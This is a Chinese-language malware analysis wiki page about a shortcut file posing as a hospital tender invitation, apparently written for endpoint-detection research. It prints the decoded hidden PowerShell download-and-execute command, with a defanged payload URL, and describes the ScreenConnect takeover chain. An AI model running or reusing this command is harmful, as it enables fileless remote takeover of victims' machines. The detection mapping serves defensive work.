---
type: sample-analysis
title: "Windows 2026-11 ConnectWise 商业 RMM 医疗招标诱饵 RFP_Invitation_MGH-2026-1047.lnk（-EncodedCommand 无文件拉取 im-quirky[.]com/csr/payload.ps1 实样）"
track: "高危权限诱导"
platform: "Windows"
family: "ConnectWise-HealthcareRFP-LNK"
sha256: "d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365"
sample_date: "2026-11-04"
source_pool: "live_malwarebazaar"
sample_on_disk: true
local_sample_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/d08569427291a4ec/d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365.lnk"
local_archive_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365.zip"
parent_page: "[事件] 报税季假冒IRS税务文档预览页诱导点击下载运行预配置ScreenConnect远控.md"
attack_surface: ["Windows-LNK-PowerShell-Dropper", "Windows-Commercial-RMM-Abuse"]
coercion_mechanisms: ["hospital-mgh-rfp-procurement-invitation-lure"]
evasion_techniques: ["utf16le-base64-encodedcommand-iex-fileless", "shell32-document-icon-masquerade"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
---

# Windows 2026-11 ConnectWise 商业 RMM 医疗招标诱饵 RFP_Invitation_MGH-2026-1047.lnk（-EncodedCommand 无文件拉取 im-quirky[.]com/csr/payload.ps1 实样）

> 归属主线：`高危权限诱导` | 平台：`Windows` | 家族：`ConnectWise-HealthcareRFP-LNK` | 关联事件页：[[[事件] 报税季假冒IRS税务文档预览页诱导点击下载运行预配置ScreenConnect远控]]

## 1. 样本基础档案与本地落盘索引

| 字段 | 取值 |
| --- | --- |
| **SHA-256（解压后实样）** | `d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365` |
| **归档 SHA-256（MalwareBazaar）** | `d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365` |
| **原始样本名 / 格式 / 体积** | `RFP_Invitation_MGH-2026-1047 .lnk` / `lnk` / `2,655` bytes |
| **捕获时间 / 家族标签** | `2026-11-04` / `ConnectWise` |
| **本地解压样本路径（永久留存）** | [d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365.lnk](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/d08569427291a4ec/d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365.lnk) |
| **本地原始加密归档（永久留存）** | [d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365.zip) |

## 2. 核心逆向发现与攻击手法剖析

2026-11-04 实时捕获的针对医疗与政企招投标部门的 **`ConnectWise ScreenConnect` 合法 RMM 投递快捷方式 `RFP_Invitation_MGH-2026-1047 .lnk`**（2,655 字节，冒充麻省总医院 MGH 2026 年度招标邀请函）。快捷方式使用 `shell32.dll` 图标并保留构建机路径 `C:\Users\showb\AppData\Local\Temp`，直接向无窗 PowerShell 传入 UTF-16LE `-EncodedCommand`（实测完整解码为 **`iex(New-Object Net.WebClient).DownloadString('hxxps://im-quirky[.]com/csr/payload[.]ps1')`**），全程无文件拉起预配置好的合法 `ConnectWise` 远控代理接管企业主机！

### 实测字节级取证证据
- `-EncodedCommand` 完整解码铁证：`-w hidden -ep bypass -EncodedCommand ...` 解码为 `iex(New-Object Net[.]WebClient)[.]DownloadString('hxxps://im-quirky[.]com/csr/payload[.]ps1')`。

## 3. 端到端诱骗与执行链条

冒充知名医院发送招标邀请压缩包 -> 双击 `.lnk` 无窗执行 Base64 PowerShell -> 无文件拉取 `payload.ps1` 静默安装预配置 `ConnectWise` RMM 服务实现持久控机。

## 4. 端安全检测智能体分层检出映射（SG / HSDR / page-tagger / 3B-Agent）

- **可覆盖检测层**：`SG, HSDR, 3B-Agent`
- **分层检出与防御落地**：`SG` 解码 `.lnk` `-EncodedCommand` 命中 `iex(New-Object Net.WebClient).DownloadString` 直接 100% 静态判黑；`HSDR` 阻断 `powershell.exe` 静默安装非授权 `ScreenConnect`/`ConnectWise` 服务。
